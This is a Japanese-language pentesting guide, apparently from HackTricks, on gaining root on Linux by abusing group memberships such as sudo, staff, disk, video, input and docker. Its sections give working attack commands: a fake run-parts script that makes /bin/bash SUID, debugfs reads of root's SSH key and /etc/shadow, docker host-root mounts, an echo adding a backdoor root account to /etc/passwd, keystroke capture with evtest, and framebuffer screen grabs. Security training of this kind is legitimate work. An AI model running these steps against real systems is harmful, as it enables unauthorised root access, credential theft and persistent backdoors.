# <span class="translation-source-anchor" id="interesting-groups---linux-privesc"></span>興味深いグループ - Linux権限昇格

{{#include ../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="sudoadmin-groups"></span>sudo／管理者グループ

### <span class="translation-source-anchor" id="pe---method-1"></span>**権限昇格 - 方法1**

**場合によっては**、システムの **/etc/sudoers**ポリシー（またはそこから読み込まれるファイル）に、次のようなエントリが含まれています。<sup>[[3]](#references)</sup>

```bash
# Allow members of group sudo to execute any command
%sudo	ALL=(ALL:ALL) ALL

# Allow members of group admin to execute any command
%admin 	ALL=(ALL:ALL) ALL
```

これは、いずれかのエントリに一致するユーザーが、`sudo`を使って任意のコマンドを任意の対象ユーザーとして実行できることを意味します（ポリシーのほかの条件に従います）。<sup>[[3]](#references)</sup>

この場合、**rootになるには次を実行するだけです**：

```
sudo su
```

`sudo -l`で、ユーザー名のみを指定した`adduser`の制限付き実行が許可されている場合、まだ存在しない同名のプライマリグループが作成されるか確認してください。そのグループに属する新しいアカウントは、有効なsudoersポリシーですでに`%group`に権限が付与されていれば、権限を得る可能性があります。これを権限昇格経路とみなす前に、グループ作成の挙動とグループに対するルールの両方を確認してください。アカウントの作成はシステムに変更を加えるため、まずポリシーを確認してください。

### <span class="translation-source-anchor" id="pe---method-2"></span>権限昇格 - 方法2

すべてのSUIDバイナリを見つけ、**Pkexec**があるか確認します：

```bash
find / -perm -4000 2>/dev/null
```

**pkexecがSUIDバイナリである場合**でも、polkitが要求されたアクションを許可した場合に限り、別のユーザーとしてプログラムを実行できます。SUIDビットがあるだけでroot権限が保証されるわけではありません。**sudo**や**admin**への所属だけで十分だと決めつけず、インストール済みのポリシーと対象セッションの認可を確認してください。<sup>[[4]](#references)[[5]](#references)</sup>

別経路である[CVE-2021-4034](https://www.qualys.com/2022/01/25/cve-2021-4034/pwnkit.txt)については、まず`pkexec`が実行可能な**root所有のSUID**ファイルであることを確認してください。そのビットが設定されていないインストール済みバイナリは、勧告で説明されているローカルSUID権限昇格には該当しません。上流のバージョン文字列は手掛かりにすぎません。ディストリビューションは[古いパッケージバージョンに修正をバックポートする](https://ubuntu.com/security/CVE-2021-4034)場合があるため、脆弱だと判断する前に、インストール済みのベンダーパッケージと緩和策を確認してください。

[CVE-2021-3560](https://securitylab.github.com/advisories/GHSL-2021-074-polkit/)は別のpolkit経路であり、`pkexec`のSUID脆弱性ではなく、D-Bus認可の競合状態です。インストール済みのベンダー提供polkitパッケージと、到達可能な特権付きD-Busアクションで有用な変更を実行できるかを確認してください。アカウント作成経路にはAccountsServiceのような適切なサービスも必要であり、新しいグループにsudoアクセスが付与されるかは有効なsudoポリシーによって決まります。報告されているpolkitのバージョンやサービスがインストールされているという事実だけでは、いずれも候補にすぎません。特にベンダーが[修正をバックポートしている](https://access.redhat.com/security/cve/cve-2021-3560)場合は注意してください。受動的な調査で競合状態を引き起こしてはなりません。

古いLocal Authorityバックエンドをまだ使用しているディストリビューションでは、次のコマンドでグループルールを確認してください：

```bash
cat /etc/polkit-1/localauthority.conf.d/*
```

該当するグループ名や既定値はディストリビューションによって異なります。ローカルポリシーで指定されているグループのみが、ここで役立ちます。<sup>[[5]](#references)</sup>

**rootになるには次を実行できます**：

```bash
pkexec "/bin/sh" #Authentication is required according to the local policy
```

**pkexec**を実行しようとして、次の**エラー**が表示された場合：

```bash
polkit-agent-helper-1: error response to PolicyKit daemon: GDBus.Error:org.freedesktop.PolicyKit1.Error.Failed: No session for cookie
==== AUTHENTICATION FAILED ===
Error executing command as another user: Not authorized
```

認証エージェントが登録されていないSSHセッションでは、ポリシー上はアクションが許可される場合でも、`pkexec`がこのエラーで失敗することがあります。polkitでは、デスクトップ環境以外のセッション向けのテキスト認証エージェントとして`pkttyagent`が説明されています。正確な挙動はバージョンやディストリビューションによって異なるため、ローカルのポリシーとエージェントの設定を確認してください。影響を受ける一部のNixOSバージョンで報告されている回避策では、**2つの異なるSSHセッション**を使用します。<sup>[[1]](#references)[[4]](#references)[[5]](#references)</sup>

あるアカウントによる`su`へのアクセスを拒否するACLが制御するのはその実行ファイルであり、管理者権限で許可された操作に至るあらゆる経路ではありません。管理者の認証情報が別途漏えいしている場合は、有効なpolkitポリシーで、`systemd-run`を使った一時的なシステムサービスの起動など、別の操作が許可されているかを確認し、認証エージェントがどのIDを受け入れるか、起動されたサービスがどのIDで実行されるかを確認してください。[Polkitは、セッション所有者としての認証と管理者としての認証を区別します](https://polkit.pages.freedesktop.org/polkit/polkit.8.html)。また、一方、[systemd-run はシステムマネージャーに一時的なサービスを要求できます](https://systemd.io/CONTROL_GROUP_INTERFACE/) 履歴エントリ、インストール済みコマンド、または読み取り可能なポリシーファイルだけでは、認可や認証情報の有効性は確認できません。受動的な調査では、認証情報を送信したりユニットを起動したりしないでください。

```bash:session1
echo $$ #Step1: Get current PID
pkexec "/bin/bash" #Step 3, execute pkexec
#Step 5, if correctly authenticate, you will have a root session
```

```bash:session2
pkttyagent --process <PID of session1> #Step 2, attach pkttyagent to session1
#Step 4, you will be asked in this session to authenticate to pkexec
```

## <span class="translation-source-anchor" id="wheel-group"></span>Wheelグループ

sudoersポリシーに次のエントリが含まれている場合もあります。

```
%wheel	ALL=(ALL:ALL) ALL
```

これは、このエントリに該当するユーザーが、ポリシーの他の条件に従い、`sudo`を使って任意の対象ユーザーとして任意のコマンドを実行できることを意味します。<sup>[[3]](#references)</sup>

この場合、**rootになるには次を実行するだけです**。

```
sudo su
```

## <span class="translation-source-anchor" id="shadow-group"></span>Shadowグループ

権限設定で許可されているシステムでは、**shadow**グループのユーザーは **/etc/shadow**を**読み取る**ことができます。対象システムの実際のモードとACLを確認してください。<sup>[[6]](#references)[[7]](#references)</sup>

```
-rw-r----- 1 root shadow 1824 Apr 26 19:10 /etc/shadow
```

そのため、ファイルを読み取り、**ハッシュの一部をクラック**してみてください。

ハッシュを調査する際の、ロック状態に関する簡単な補足です。
- `!`または`*`を含むエントリでは、通常、パスワードによる対話型ログインはできません。
- `!hash`は、パスワードがロックされていることを意味します。残りの文字列は、ロック前のパスワード欄の内容を表します。
- `*`を含むフィールドは有効な`crypt(3)`ハッシュではなく、UNIXパスワードによるログインを防ぎます。これだけから、以前にパスワードが設定されていたかどうかを推測しないでください。
直接ログインできない場合でも、アカウントの分類には役立ちます。<sup>[[6]](#references)</sup>

## <span class="translation-source-anchor" id="staff-group"></span>Staffグループ

**staff**：root権限なしで、ユーザーがシステムにローカルな変更（`/usr/local`）を加えられるようにします（`/usr/local/bin`内の実行ファイルはすべてのユーザーのPATH変数に含まれ、同名の`/bin`や`/usr/bin`内の実行ファイルを「上書き」できる点に注意してください）。監視やセキュリティとの関連がより強い「adm」グループと比較してください。<sup>[[2]](#references)[[7]](#references)</sup>

以下の例のように、Debianの設定で`PATH`内の`/usr/local/bin`が`/usr/bin`より前にある場合、パスを指定しないコマンドは最初に`/usr/local/bin`内のものとして解決されます。対象システムで実際に有効な`PATH`を確認してください。

```bash
$ echo $PATH
/usr/local/sbin:/usr/sbin:/sbin:/usr/local/bin:/usr/bin:/bin:/usr/local/games:/usr/games

# echo $PATH
/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin
```

特権プロセスが、書き込み可能な`/usr/local/bin`を通じてパスを指定しないコマンドを解決する場合、そのコマンドを置き換えると、プロセスの権限で実行される可能性があります。テストの前に、実際のパスと実行の契機を確認してください。

Ubuntuシステムでは、ログイン時に`pam_motd`がroot権限で`run-parts --lsbsysinit`を介して実行可能なスクリプトを実行します。cronジョブでも`run-parts`が使われる場合がありますが、これはディストリビューションや設定によって異なります。<sup>[[10]](#references)[[11]](#references)</sup>

```bash
$ cat /etc/crontab | grep run-parts
17 *    * * *   root    cd / && run-parts --report /etc/cron.hourly
25 6    * * *   root    test -x /usr/sbin/anacron || { cd / && run-parts --report /etc/cron.daily; }
47 6    * * 7   root    test -x /usr/sbin/anacron || { cd / && run-parts --report /etc/cron.weekly; }
52 6    1 * *   root    test -x /usr/sbin/anacron || { cd / && run-parts --report /etc/cron.monthly; }
```

新しいSSHログイン時に、`pspy`を使うと、このパスが対象上で実際に呼び出されているか確認できます。root権限なしでプロセスのコマンドラインを監視できます。<sup>[[10]](#references)[[12]](#references)</sup>

```bash
$ pspy64
2024/02/01 22:02:08 CMD: UID=0     PID=1      | init [2]
2024/02/01 22:02:10 CMD: UID=0     PID=17883  | sshd: [accepted]
2024/02/01 22:02:10 CMD: UID=0     PID=17884  | sshd: [accepted]
2024/02/01 22:02:14 CMD: UID=0     PID=17886  | sh -c /usr/bin/env -i PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin run-parts --lsbsysinit /etc/update-motd.d > /run/motd.dynamic.new
2024/02/01 22:02:14 CMD: UID=0     PID=17887  | sh -c /usr/bin/env -i PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin run-parts --lsbsysinit /etc/update-motd.d > /run/motd.dynamic.new
2024/02/01 22:02:14 CMD: UID=0     PID=17888  | run-parts --lsbsysinit /etc/update-motd.d
2024/02/01 22:02:14 CMD: UID=0     PID=17889  | uname -rnsom
2024/02/01 22:02:14 CMD: UID=0     PID=17890  | sshd: mane [priv]
2024/02/01 22:02:15 CMD: UID=0     PID=17891  | -bash
```

**悪用**

```bash
# 0x1 Add a run-parts script in /usr/local/bin/
$ vi /usr/local/bin/run-parts
#! /bin/bash
chmod 4777 /bin/bash

# 0x2 Don't forget to add a execute permission
$ chmod +x /usr/local/bin/run-parts

# 0x3 start a new ssh sesstion to trigger the run-parts program

# 0x4 check premission for `u+s`
$ ls -la /bin/bash
-rwsrwxrwx 1 root root 1099016 May 15  2017 /bin/bash

# 0x5 root it
$ /bin/bash -p
```

## <span class="translation-source-anchor" id="disk-group"></span>Diskグループ

**disk**グループへの所属は、ブロックデバイスへの生のアクセスを許可する場合があり、多くの場合**root権限に近い状態**です。Debianではほぼrootと同等と説明されていますが、対象上の実際のデバイス権限とストレージ構成を確認してください。<sup>[[7]](#references)</sup>

一般的なデバイスパスには`/dev/sd*`などがありますが、NVMeやその他のストレージ構成では異なる名前が使われます。

```bash
df -h #Find where "/" is mounted
debugfs /dev/sda1
debugfs: cd /root
debugfs: ls
debugfs: cat /root/.ssh/id_rsa
debugfs: cat /etc/shadow
```

`debugfs`はext2/ext3/ext4ファイルシステムで動作します。上記の`/root`や`/etc/shadow`などのパスは、開いたファイルシステム内のファイルを指します。一方、`dump`の第2引数は、ネイティブファイルシステム上の出力先パスです。<sup>[[8]](#references)</sup>例として、開いたファイルシステムから`/tmp/asd1.txt`を抽出し、ネイティブファイルシステム上の`/tmp/asd2.txt`に保存します：

```bash
debugfs /dev/sda1
debugfs:  dump /tmp/asd1.txt /tmp/asd2.txt
```

`-w`オプションを指定するとファイルシステムを読み書き可能な状態で開き、`write`コマンドでネイティブファイルを開いたファイルシステムにコピーします。マウント中の稼働ファイルシステムでは、直接編集すると破損するおそれがあるため使用しないでください。可能であればオフラインイメージ上で作業してください。<sup>[[8]](#references)</sup>

```bash
debugfs -w /dev/sda1
debugfs:  write /tmp/asd1.txt /tmp/asd2.txt
```

## <span class="translation-source-anchor" id="video-group"></span>Videoグループ

`w`コマンドを使うと、**システムに誰がログインしているか**を確認でき、次のような出力が表示されます。<sup>[[20]](#references)</sup>

```bash
USER     TTY      FROM             LOGIN@   IDLE   JCPU   PCPU WHAT
yossi    tty1                      22:16    5:13m  0.05s  0.04s -bash
moshe    pts/1    10.10.14.44      02:53   24:07   0.06s  0.06s /bin/bash
```

**tty1**のエントリは最初のLinux仮想コンソールを示しますが、それだけでユーザーが物理的にマシンの前にいるとは限りません。特にコンテナなどの環境では注意が必要です。<sup>[[21]](#references)</sup>

読み取り可能なフレームバッファデバイスを公開しているシステムでは、**video**グループへの所属によって、そのデバイスへのアクセスが許可される場合があります。Linuxのフレームバッファインターフェースの説明によると、`/dev/fb0`は読み取り可能なメモリデバイスで、画面のスナップショットを得るためにコピーできます。`/sys/class/graphics/fb0/virtual_size`パスは、fbdevの該当するsysfs属性が存在する場合にのみ利用できます。そのため、まず対象を確認してください。<sup>[[7]](#references)[[9]](#references)</sup>

```bash
cat /dev/fb0 > /tmp/screen.raw
cat /sys/class/graphics/fb0/virtual_size
```

インストール済みの**GIMP**がrawデータのインポーターを提供している場合は、**`screen.raw`** をそのインポーターで開きます。対応状況や設定項目はバージョンやプラグインによって異なります。<sup>[[22]](#references)</sup>

![Diskグループ - Videoグループ：Rawイメージを開くにはGIMPを使い、screen.rawファイルを選択して、ファイル形式としてRaw画像データを選択します](<../../../images/image (463).png>)

画像の幅と高さをフレームバッファの形状に合わせて設定します。出力が判読できるようになるまで、利用可能なピクセル形式／画像タイプを試してください。<sup>[[9]](#references)</sup>

![Diskグループ - Videoグループ：続いて幅と高さを画面で使用されている値に変更し、さまざまな画像タイプを試して、画面が最もよく表示されるものを選択します](<../../../images/image (317).png>)

## <span class="translation-source-anchor" id="input-group"></span>Inputグループ

`input`グループにキーボードイベントデバイスへの読み取りアクセスを許可しているシステムでは、メンバーはそのデバイスから生のキー入力を監視できる場合があります。まず実際のモードとACLを確認してください。アクティブなローカルセッションには、代わりに`uaccess` ACLを通じてアクセス権が付与される場合があり、グループ名だけではアクセスが保証されません。<sup>[[23]](#references)[[24]](#references)</sup>

キーボードの`eventX`ハンドラーを見つけ、現在のアカウントがそのノードを読み取れることを確認してから、許可された短時間のテストを`evtest`で監視します。**使用しない**でください。`--grab`は排他的なアクセスを取得し、他のアプリケーションが入力を受け取れなくなることがあります。<sup>[[25]](#references)[[26]](#references)</sup>

```bash
id -nG
cat /proc/bus/input/devices            # Match the keyboard name with its eventX handler
ls -l /dev/input/by-id/*event-kbd      # If persistent keyboard links exist
getfacl /dev/input/eventX             # Check effective group/seat ACL access
evtest /dev/input/eventX              # Stop with Ctrl-C after the test
```

`EV_KEY`が報告するのは確定したテキストではなくキーコードです。値`1`は押下、`0`は解放、`2`はリピートを表します。これにより、別のセッションでその物理キーボードから入力されたキー（認証情報を含む）が漏れるおそれがありますが、それ自体がroot権限を与えるわけではありません。デスクトップコンポジターを使用しても、rawデバイスノードへのアクセスは取り消されません。<sup>[[25]](#references)</sup>

より広範なIDとセッションの確認については、[ユーザーとセッション](../user-and-session-triage.md)を参照してください。

## <span class="translation-source-anchor" id="root-group"></span>rootグループ

**root**グループに所属していてもrootのUIDが付与されるわけではありませんが、`root`所有のグループ書き込み可能なファイルは、特権サービスやライブラリが読み込む場合、依然として注意が必要です。特権昇格経路とみなす前に、ファイルの実際の権限と用途を確認してください。

**rootメンバーが変更できるファイルを確認する**:

```bash
find / -group root -perm -g=w 2>/dev/null
```

## <span class="translation-source-anchor" id="docker-group"></span>Dockerグループ

標準的なrootfulインストールでは、`docker`グループに所属すると、Dockerデーモンへのrootレベルのアクセス権が付与されます。バインドマウントはデフォルトで読み書き可能なため、デーモンを制御できるユーザーはホストの`/`をコンテナにマウントしてホスト上のファイルを変更できます。これにより、実質的にホスト上でroot権限を得られます。<sup>[[13]](#references)[[14]](#references)[[15]](#references)</sup>

グループメンバーシップは、`/etc/group`、`/etc/gshadow`、および現在のプロセストークンの間で一致しないことがあります。`id -nG`にユーザーが表示されない一方で`newgrp docker`が成功する場合は、新しいシェルで`id`が示すグループを確認し、Dockerソケットに実際に書き込み可能か、またrootfulデーモンが稼働しているかを検証してください。グループ名だけではホストを制御できるとは限りません。自動化された`newgrp`の確認には制限時間を設け、パスワードプロンプトで列挙が停止しないようにしてください。

```bash
docker image #Get images from the docker service

#Get a shell inside a docker container with access as root to the filesystem
docker run -it --rm -v /:/mnt <imagename> chroot /mnt bash
#If you want full access from the host, create a backdoor in the passwd file
echo 'toor:$1$.ZcF5ts0$i4k6rQYzeegUkacRCvfxC0:0:0:root:/root:/bin/sh' >> /etc/passwd

#Ifyou just want filesystem and network access you can startthe following container:
docker run --rm -it --pid=host --net=host --privileged -v /:/mnt <imagename> chroot /mnt bash
```

最後に、前述の提案が気に入らない場合や、何らかの理由（Docker APIのファイアウォールなど）でうまくいかない場合は、ここで説明されているように、**特権コンテナを実行してそこから脱出する**方法もあります:

{{#ref}}
../../containers-namespaces/container-security/
{{#endref}}

Dockerソケットへの書き込み権限がある場合は、Dockerソケットを悪用して特権を昇格する方法について[**こちらの記事**](../../linux-basics/linux-privilege-escalation/index.html#writable-docker-socket)をお読みください。

{{#ref}}
https://github.com/KrustyHack/docker-privilege-escalation
{{#endref}}

{{#ref}}
https://fosterelli.co/privilege-escalation-via-docker.html
{{#endref}}

## <span class="translation-source-anchor" id="lxclxd-group"></span>lxc/lxdグループ

{{#ref}}
lxd-privilege-escalation.md
{{#endref}}

## <span class="translation-source-anchor" id="adm-group"></span>admグループ

通常、**`adm`** グループの**メンバー**には、_/var/log/_ 内にあるログファイルを**読み取る**権限があります。\
したがって、このグループに属するユーザーを侵害した場合は、必ず**ログを確認**してください。<sup>[[7]](#references)</sup>

## <span class="translation-source-anchor" id="backup--operator--lp--mail-groups"></span>backup / operator / lp / mailグループ

これらのグループの意味は、サービスやディストリビューションによって異なります。Debianでは、`backup`は委任されたバックアップ／復元、`lp`はプリンターデーモン、`mail`は`/var/mail`に関連付けられています。メンバーシップを特権昇格経路とみなす前に、ローカルの権限を確認してください。<sup>[[7]](#references)</sup>

これらは直接root権限を得る経路というより、**認証情報を発見する**手掛かりになることがよくあります:
- **backup**: 設定ファイル、鍵、データベースダンプ、トークンを含むアーカイブが見つかる可能性があります。
- **operator**: プラットフォーム固有の運用アクセスにより、機密性の高い実行時データが漏えいする可能性があります。
- **lp**: 印刷キューやスプールに文書の内容が含まれている場合があります。
- **mail**: メールスプールから、パスワードリセットリンク、ワンタイムパスワード、内部認証情報が漏れる可能性があります。

ここでのグループ所属は、価値の高いデータ露出の発見事項として扱い、パスワードやトークンの使い回しを調査してください。

## <span class="translation-source-anchor" id="auth-group"></span>auth グループ

OpenBSD では、S/Key が設定されている場合、`/etc/skey` の所有者は `root:auth` であり、その記録へのアクセスには `auth` グループが必要です；YubiKey の記録は `/var/db/yubikey` に保存されます。<sup>[[16]](#references)[[17]](#references)</sup> S/Key または YubiKey が有効な脆弱な OpenBSD 6.6 の設定では、`auth` 権限を持つローカルユーザーが root 権限を取得できました；Qualys は前提条件とエクスプロイトの手順を解説しており、リンク先の PoC はそれを実装しています。<sup>[[18]](#references)[[19]](#references)</sup>



## <span class="translation-source-anchor" id="references"></span>参考資料

- [1] [GUI セッションなしでの pkexec/pkttyagent 認証（NixOS issue #18012）](https://github.com/NixOS/nixpkgs/issues/18012#issuecomment-335350903)
- [2] [SystemGroups — Debian Wiki](https://wiki.debian.org/SystemGroups)
- [3] [sudoers(5) — sudo — Debian マニュアルページ](https://manpages.debian.org/bookworm/sudo/sudoers.5.en.html)
- [4] [pkexec — polkit リファレンスマニュアル](https://polkit.pages.freedesktop.org/polkit/pkexec.1.html)
- [5] [polkit — polkit リファレンスマニュアル](https://polkit.pages.freedesktop.org/polkit/polkit.8.html)
- [6] [shadow(5) — Linux マニュアルページ](https://man7.org/linux/man-pages/man5/shadow.5.html)
- [7] [Debian セキュリティマニュアル](https://www.debian.org/doc/manuals/securing-debian-manual/securing-debian-manual.en.pdf)
- [8] [debugfs(8) — Linux マニュアルページ](https://www.man7.org/linux/man-pages/man8/debugfs.8.html)
- [9] [フレームバッファデバイス — Linux カーネルのドキュメント](https://docs.kernel.org/fb/framebuffer.html)
- [10] [update-motd(5) — Ubuntu マニュアルページ](https://manpages.ubuntu.com/manpages/resolute/man5/update-motd.5.html)
- [11] [run-parts(8) — Debian マニュアルページ](https://manpages.debian.org/unstable/debianutils/run-parts.8.en.html)
- [12] [pspy — 非特権ユーザー向け Linux プロセス監視ツール](https://github.com/DominicBreuker/pspy)
- [13] [Docker Engine security](https://docs.docker.com/engine/security/)
- [14] [root 以外のユーザーとして Docker を管理する](https://docs.docker.com/engine/install/linux-postinstall)
- [15] [コンテナの実行 — Docker ドキュメント](https://docs.docker.com/engine/containers/run/)
- [16] [skey(5) — OpenBSD マニュアルページ](https://man.openbsd.org/skey.5)
- [17] [login_yubikey(8) — OpenBSD マニュアルページ](https://man.openbsd.org/login_yubikey.8)
- [18] [OpenBSD の認証に関する脆弱性 — Qualys セキュリティアドバイザリ](https://www.openwall.com/lists/oss-security/2019/12/04/5)
- [19] [openbsd-authroot — ローカルエクスプロイト PoC](https://raw.githubusercontent.com/bcoles/local-exploits/master/CVE-2019-19520/openbsd-authroot)
- [20] [w(1) — Linux マニュアルページ](https://man7.org/linux/man-pages/man1/w.1.html)
- [21] [Linux 割り当てデバイス（4.x 以降）](https://docs.kernel.org/6.16/admin-guide/devices.html)
- [22] [画像のインポートとエクスポート — GIMP ドキュメント](https://docs.gimp.org/3.0/en/gimp-prefs-import-export.html)
- [23] [beep デバイスの権限に関するガイダンス — Debian Sources](https://sources.debian.org/src/beep/1.4.9-1/PERMISSIONS.md)
- [24] [sd-login — systemd マニュアル](https://freedesktop.org/software/systemd/man/latest/sd-login.html)
- [25] [入力イベントコード — Linux カーネルドキュメント](https://docs.kernel.org/5.18/input/event-codes.html)
- [26] [evtest(1) — Debian マニュアルページ](https://manpages.debian.org/bookworm/evtest/evtest.1.en.html)
{{#include ../../../banners/hacktricks-training.md}}
